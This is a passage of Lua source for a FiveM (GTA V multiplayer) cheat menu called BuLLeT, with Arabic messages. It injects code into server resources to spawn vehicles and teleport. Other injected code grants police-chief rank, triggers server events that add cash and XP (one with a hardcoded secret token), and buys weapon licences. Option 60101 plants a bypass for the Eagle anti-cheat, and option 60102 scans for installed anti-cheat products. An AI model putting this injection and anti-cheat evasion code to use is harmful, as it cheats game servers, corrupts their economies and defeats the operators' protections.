            local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
            if vehicle and vehicle ~= 0 then
                SetVehicleGravityAmount(vehicle, 9.8)
                SetVehicleStrong(vehicle, false)
            end
        ]])
    end

elseif id == 80109 then
    if item.checked then
        SendNotification(" Boost عند Shift", "تم تفعيل التسارع ")
        MachoInjectResource("any", [[
            shiftBoostEnabled = true
            Citizen.CreateThread(function()
                while shiftBoostEnabled do
                    Citizen.Wait(0)
                    local ped = PlayerPedId()
                    if IsPedInAnyVehicle(ped, false) then
                        local vehicle = GetVehiclePedIsIn(ped, false)
                        if vehicle ~= 0 and DoesEntityExist(vehicle) and IsControlPressed(0, 21) then
                            ApplyForceToEntity(vehicle, 1, 0.0, 4.0, 0.0, 0.0, 0.0, 0.0, 0, true, true, true, true, true)
                        end
                    end
                end
            end)
        ]])
    else
        SendNotification(" Boost عند Shift", "تم تعطيله ")
        MachoInjectResource("any", [[shiftBoostEnabled = false]])
    end
end


    elseif currentSection == 802 then
        if id == 80201 then
            MachoExecuteDuiScript(menuDui, [[
                showInputBox("Enter vehicle model name", "spawnVehicle");
                window.addEventListener('message', function(event) {
                    if (event.data.action === 'inputSubmitted' && event.data.callbackId === 'spawnVehicle') {
                        var model = event.data.text;
                        if (model && model.trim() !== "") {
                            MachoInjectResource('any', 'local m="' + model + '";local h=GetHashKey(m);RequestModel(h);while not HasModelLoaded(h)do Wait(0)end;local p=PlayerPedId();local c=GetEntityCoords(p);local v=CreateVehicle(h,c.x,c.y,c.z,GetEntityHeading(p),true,false);SetPedIntoVehicle(p,v,-1);SetEntityAsNoLongerNeeded(v);SetModelAsNoLongerNeeded(h);');
                            SendNotification("Vehicles", "Spawned: " + model);
                        }
                    }
                });
            ]])
        elseif id == 80202 then
            MachoInjectResource("any", [[
                local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                if vehicle ~= 0 then
                    local plate = string.upper(string.sub(GetPlayerName(PlayerId()), 1, 3)) .. math.random(100, 999)
                    SetVehicleNumberPlateText(vehicle, plate)
                    SendNotification("المركبات", "اللوحة الجديدة: " .. plate)
                else
                    SendNotification("خطأ", "لم يتم العثور على مركبة")
                end
            ]])
        elseif id == 80203 then
            MachoInjectResource("any", [[
                local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                if vehicle ~= 0 then
                    SetVehicleDirtLevel(vehicle, 0.0)
                    SendNotification("المركبات", "تم تنظيف المركبة")
                end
            ]])
        end

    elseif currentSection == 803 then
        if id == 80301 then
            MachoInjectResource("any", [[
                local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                if vehicle ~= 0 then
                    DeleteVehicle(vehicle)
                    SendNotification("المركبات", "تم حذف المركبة")
                end
            ]])
        elseif id == 80302 then
            MachoInjectResource("any", [[
                local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                if vehicle ~= 0 then
                    SetVehicleOnGroundProperly(vehicle)
                    SendNotification("المركبات", "تم قلب المركبة إلى وضعها الطبيعي")
                end
            ]])
        elseif id == 80303 then
            MachoInjectResource("any", [[
                local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                if vehicle ~= 0 then
                    SetVehicleFixed(vehicle)
                    SetVehicleDirtLevel(vehicle, 0.0)
                    SendNotification("المركبات", "تم إصلاح وتنظيف المركبة")
                end
            ]])
        elseif id == 80304 then
            MachoInjectResource("any", [[
                local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                if vehicle ~= 0 then
                    SetEntityVelocity(vehicle, 0.0, 0.0, 0.0)
                    SendNotification("المركبات", "توقفت المركبة")
                end
            ]])
        end
    end
end

if tab.name == "ESX" then
    if currentSection == 701 then
        if id == 70101 then
            MachoInjectResource('vrp', [[
                TriggerEvent('devpao:newjobevent:check')
                TriggerEvent('esx:setJob', {
                    name = "police",
                    label = "شرطة",
                    grade = 9,
                    grade_name = "chief",
                    grade_label = "رئيس الشرطة"
                })
            ]])
            SendNotification("نجاح!", "تم تعيين رتبة وظيفة الشرطة إلى 90")
        elseif id == 70102 then
            MachoInjectResource('any', [[ TriggerEvent('esx_society:openBossMenu', 'god') ]])
        end

    elseif currentSection == 702 then
        if id == 70201 then
            MachoInjectResource('any', [[
                Citizen.CreateThread(function()
                    for i = 1, 10 do
                        Citizen.Wait(1000)
                        local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
                        if DoesEntityExist(vehicle) then
                            SetVehicleFixed(vehicle)
                        end
                    end
                end)
            ]])
            SendNotification("ESX", "الإصلاح التلقائي مفعل لمدة 10 ثوانٍ")
        end

    elseif currentSection == 703 then
        if id == 70301 then
            MachoInjectResource('any', [[
                local playerPed = PlayerPedId()
                local active, wayPos = GetGpsWaypointRouteEnd()
                if active then
                    SetEntityCoords(playerPed, wayPos)
                end
            ]])
            SendNotification("ESX", "تم النقل إلى النقطة المحددة")

        elseif id == 70302 then
            MachoInjectResource('any', [[ TriggerEvent('wk:clearScreen') ]])
        elseif id == 70303 then
            MachoInjectResource('any', [[ TriggerEvent('esx_ambulancejob:revive') ]])
            SendNotification("ESX", "تم الانعاش")
        elseif id == 70304 then
            MachoInjectResource('any', [[ SetEntityHealth(PlayerPedId(), 200) ]])
            SendNotification("ESX", "تم ضبط الصحة إلى 200")
        elseif id == 70305 then
            MachoInjectResource('any', [[ TriggerEvent('esx:deleteVehicle') ]])
        elseif id == 70306 then
            MachoInjectResource('any', [[
                local players = GetActivePlayers()
                local closestDistance = -1
                local closestPlayer = -1
                local playerPed = PlayerPedId()
                local playerCoords = GetEntityCoords(playerPed)

                for _, player in ipairs(players) do
                    local targetPed = GetPlayerPed(player)
                    if targetPed ~= playerPed then
                        local targetCoords = GetEntityCoords(targetPed)
                        local distance = GetDistanceBetweenCoords(playerCoords, targetCoords, true)
                        if closestDistance == -1 or distance < closestDistance then
                            closestPlayer = player
                            closestDistance = distance
                        end
                    end
                end

                if closestPlayer ~= -1 then
                    local playerModel = GetEntityModel(GetPlayerPed(closestPlayer))
                    SetPlayerModel(PlayerId(), playerModel)
                    Wait(100)
                    ClonePedToTarget(GetPlayerPed(closestPlayer), PlayerPedId())
                end
            ]])
            SendNotification("ESX", "تم نسخ اللاعب")
        end

    elseif currentSection == 704 then
        if id == 70401 then
            MachoInjectResource('any', [[ TriggerServerEvent("esx:addMoney", 100000) ]])
            SendNotification("ESX", "تم إضافة 100 ألف نقدًا")
        elseif id == 70402 then
            MachoInjectResource('any', [[ TriggerServerEvent("esx_xp:addXP", 500) ]])
            SendNotification("ESX", "تم إضافة 500 خبرة")
        elseif id == 70403 then
            MachoInjectResource('any', [[
                TriggerServerEvent("utkK2HJD_oh:rewardCash", "adj28^hdkn@vni%%2qq98Dhnh@ebn", securityToken)
            ]])
            SendNotification("مكافأة نقدية", "تم تفعيل rewardCash")
        elseif id == 70404 then
            MachoInjectResource('any', [[
                TriggerServerEvent('esx_licenseshop:buyLicenseShotgun')
                TriggerServerEvent('esx_licenseshop:buyLicenseAssault')
                TriggerServerEvent('esx_licenseshop:buyLicenseSMG')
                TriggerServerEvent('esx_licenseshop:buyLicenseMelee')
                TriggerServerEvent('esx_licenseshop:buyLicenseHandgun')
            ]])
        elseif id == 70405 then
            MachoInjectResource('any', [[
                TriggerServerEvent('zahya_xplevel:updateCurrentPlayerXP_clientSide','remove',-500,'ضربكفللاعب')
            ]])
        end
    end
end

if tab.name == "Other" then
    if currentSection == 601 then
        if id == 60101 then
            MachoInjectResource2(3, "EC_AC", [[
                Citizen.CreateThread(function()
                    local originalFunctions = {}
                    local debugLog = {}
                    local bypassApplied = false

                    local functionsToBypass = {
                        { name = "ECDetectLoader", custom = function(...) return nil end },
                        { name = "ECDetect", custom = function(...) return nil end },
                        { name = "VerfiyInjection", returnValue = false },
                        { name = "checkFunctionRed", returnValue = false },
                        { name = "TriggerServerEvent", custom = function(...) return nil end }
                    }

                    local nativesToBypass = {
                        { hash = "0x048746E388762E11", returnValue = false }, -- NETWORK_IS_IN_SPECTATOR_MODE
                        { hash = "0x12103B9E0C9F92FB", returnValue = false }  -- NETWORK_IS_ACTIVITY_SPECTATOR
                    }

                    local function isSandboxed()
                        return not _G.Citizen or not _G.Citizen.InvokeNative
                    end

                    local function overrideFunction(name, returnValue, custom)
                        if _G[name] and not originalFunctions[name] then
                            originalFunctions[name] = _G[name]
                            if custom then
                                _G[name] = custom
                            else
                                _G[name] = function(...) return returnValue end
                            end
                        end
                    end

                    local function overrideNative(hash, returnValue, custom)
                        local nativeHash = tonumber(hash, 16)
                        if nativeHash then
                            local originalInvoke = Citizen.InvokeNative
                            Citizen.InvokeNative = function(h, ...)
                                if h == nativeHash then
                                    if custom then return custom(...) else return returnValue end
                                end
                                return originalInvoke(h, ...)
                            end
                        end
                    end

                    local function applyBypass()
                        for _, func in ipairs(functionsToBypass) do
                            overrideFunction(func.name, func.returnValue, func.custom)
                        end
                        for _, native in ipairs(nativesToBypass) do
                            overrideNative(native.hash, native.returnValue, native.custom)
                        end
                        bypassApplied = true
                    end

                    applyBypass()
                    Citizen.CreateThread(function()
                        while true do
                            Citizen.Wait(3000)
                            applyBypass()
                        end
                    end)
                end)

                if type(VerfiyInjection) == "function" then VerfiyInjection = function() return true end end
                if type(checkFunctionRed) == "function" then checkFunctionRed = function() return false end end
            ]])
            SendNotification("قائمة BuLLeT", "تم تحميل تجاوز مضاد الغش Eagle.")

        elseif id == 60102 then
            local function notify(fmt, ...)
                SendNotification("[فاحص مضاد الغش] قائمة BuLLeT", string.format(fmt, ...))
            end

            local function ResourceFileExists(resourceName, fileName)
                return LoadResourceFile(resourceName, fileName) ~= nil
            end

            local numResources = GetNumResources()
            local acFiles = {
                { name = "ai_module_fg-obfuscated.lua", acName = "FiveGuard" },
                { name = "client/main.lua", acName = "Eagle Anti Cheat" }
            }

            for i = 0, numResources - 1 do
                local resourceName = GetResourceByFindIndex(i)
                local resourceLower = string.lower(resourceName)

                for _, acFile in ipairs(acFiles) do
                    if ResourceFileExists(resourceName, acFile.name) then
                        if acFile.acName == "Eagle Anti Cheat" and resourceName == "EC_AC" then
                            local fileContent = LoadResourceFile(resourceName, acFile.name)
                            if fileContent and fileContent:find("EC-PANEL") then
                                notify("Anti-Cheat: %s", acFile.acName)
                                return
                            end
                        else
                            notify("Anti-Cheat: %s", acFile.acName)
                            return
                        end
                    end
                end

                local friendly = nil
                if resourceLower:sub(1, 7) == "reaperv" then friendly = "ReaperV4"
                elseif resourceLower:sub(1, 4) == "ec" then friendly = "EC_AC"
                elseif resourceLower:sub(1, 4) == "fini" then friendly = "FiniAC"
                elseif resourceLower:sub(1, 7) == "chubsac" then friendly = "ChubsAC"
                elseif resourceLower:sub(1, 6) == "fireac" then friendly = "FireAC"
                elseif resourceLower:sub(1, 7) == "drillac" then friendly = "DrillAC"
                elseif resourceLower:sub(-7) == "eshield" then friendly = "WaveShield"
                elseif resourceLower:sub(-10) == "likizao_ac" then friendly = "Likizao-AC"
                elseif resourceLower:sub(1, 5) == "greek" then friendly = "GreekAC"
                elseif resourceLower == "pac" then friendly = "PhoenixAC"
                elseif resourceLower == "electronac" then friendly = "ElectronAC"
                end

                if friendly then
                    notify("Anti-Cheat: %s", friendly)
                    return
                end
            end

            notify("No Anti-Cheat found")
        end

    elseif currentSection == 602 then
        -- Resource Start/Stop (handled dynamically below)
        local resourceName = item.label
        if item.checked == nil then
            -- First click: show confirmation
            SendNotification("Resource", "Click again to toggle: " .. resourceName)
            item.checked = true
        else
            -- Second click: toggle
            local currentState = GetResourceState(resourceName)
            if currentState == "started" or currentState == "starting" then
                MachoResourceStop(resourceName)
                SendNotification("Resource", "Stopped: " .. resourceName)
            else
                MachoResourceStart(resourceName)
                SendNotification("Resource", "Started: " .. resourceName)
            end
            item.checked = nil
        end
        SendCurrentMenu()

    elseif currentSection == 603 then
        if id == 60301 then
            -- Refresh handled by UI display (no action needed here)
            SendNotification("Server Info", "Refreshed")
        elseif id == 60302 then
    local endpoint = GetCurrentServerEndpoint() or "127.0.0.1:30120"
    local serverIP, serverPort = "127.0.0.1", "30120"
    
    if endpoint ~= "N/A" then
        local ip, port = string.match(endpoint, "([^:]+):?(%d*)")
        if ip then serverIP = ip end
        if port and port ~= "" then serverPort = port end
    end

    MachoSetClipboardText(serverIP .. ":" .. serverPort)
    SendNotification("Server Info", "IP copied: " .. serverIP .. ":" .. serverPort)
end
    end
end

    Citizen.Wait(100)
    isProcessing = false
end

function MoveSelection(direction)
    if isProcessing then return end
    isProcessing = true
    
    local tab = menuTabs[currentTabIndex]
    local currentMenu = currentSection and tab.sections[currentSection] or tab.main
    
    if not currentMenu then 
        isProcessing = false 
        return 
    end
    
    local newIndex = currentIndex + direction
    
    -- Handle wrap-around
    if newIndex < 0 then
        newIndex = #currentMenu - 1
    elseif newIndex >= #currentMenu then
        newIndex = 0
    end
    
    currentIndex = newIndex
    SendCurrentMenu()
    
    Citizen.Wait(100)
    isProcessing = false
end

Citizen.CreateThread(function()
    while true do
        Citizen.Wait(0)
        local ped = PlayerPedId()

        -- فتح/إغلاق المنيو بالـ HOME (213) حتى لو مكلبش
        if IsControlJustPressed(0, 213) then
            if menuOpen then
                CloseMenu()
            else
                SetPlayerControl(PlayerId(), true, 0) -- يسمح للكيبورد بالعمل حتى لو مكلبش
                OpenMenu()
            end
            Citizen.Wait(150)
        end

        if menuOpen then
            -- تبويبات
            if IsControlJustPressed(0, 44) then -- Q
                currentTabIndex = currentTabIndex - 1
                if currentTabIndex < 1 then currentTabIndex = #menuTabs end
                currentSection = nil
                currentIndex = 0
                MachoSendDuiMessage(menuDui, json.encode({action = "setTabIndex", index = currentTabIndex - 1}))
                SendCurrentMenu()
                Citizen.Wait(100)
            end

            if IsControlJustPressed(0, 38) then -- E
                currentTabIndex = currentTabIndex + 1
                if currentTabIndex > #menuTabs then currentTabIndex = 1 end
                currentSection = nil
                currentIndex = 0
                MachoSendDuiMessage(menuDui, json.encode({action = "setTabIndex", index = currentTabIndex - 1}))
                SendCurrentMenu()
                Citizen.Wait(100)
            end

            -- رجوع أو إغلاق
            if IsControlJustPressed(0, 177) then -- BACKSPACE
                if currentSection then
                    currentSection = nil
                    currentIndex = 0
                    SendCurrentMenu()
                else
                    CloseMenu()
                end
                Citizen.Wait(100)
            end

            -- تنقل واختيار
            if IsControlJustPressed(0, 172) then MoveSelection(-1) Citizen.Wait(50) end -- UP
            if IsControlJustPressed(0, 173) then MoveSelection(1) Citizen.Wait(50) end  -- DOWN
            if IsControlJustPressed(0, 191) then ExecuteOption() Citizen.Wait(50) end   -- ENTER
        end
    end
end)






function DrawText3D(x, y, z, text)
    SetTextScale(0.35, 0.35)
    SetTextFont(4)
    SetTextProportional(1)
    SetTextColour(255, 255, 255, 215)
    SetTextEntry("STRING")
    SetTextCentre(true)
    AddTextComponentString(text)
    SetDrawOrigin(x,y,z, 0)
    DrawText(0.0, 0.0)
    local factor = (string.len(text)) / 370
    DrawRect(0.0, 0.0+0.0125, 0.017 + factor, 0.03, 0, 0, 0, 75)
    ClearDrawOrigin()
end
-- END OF FILE - No extra 'end' here
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
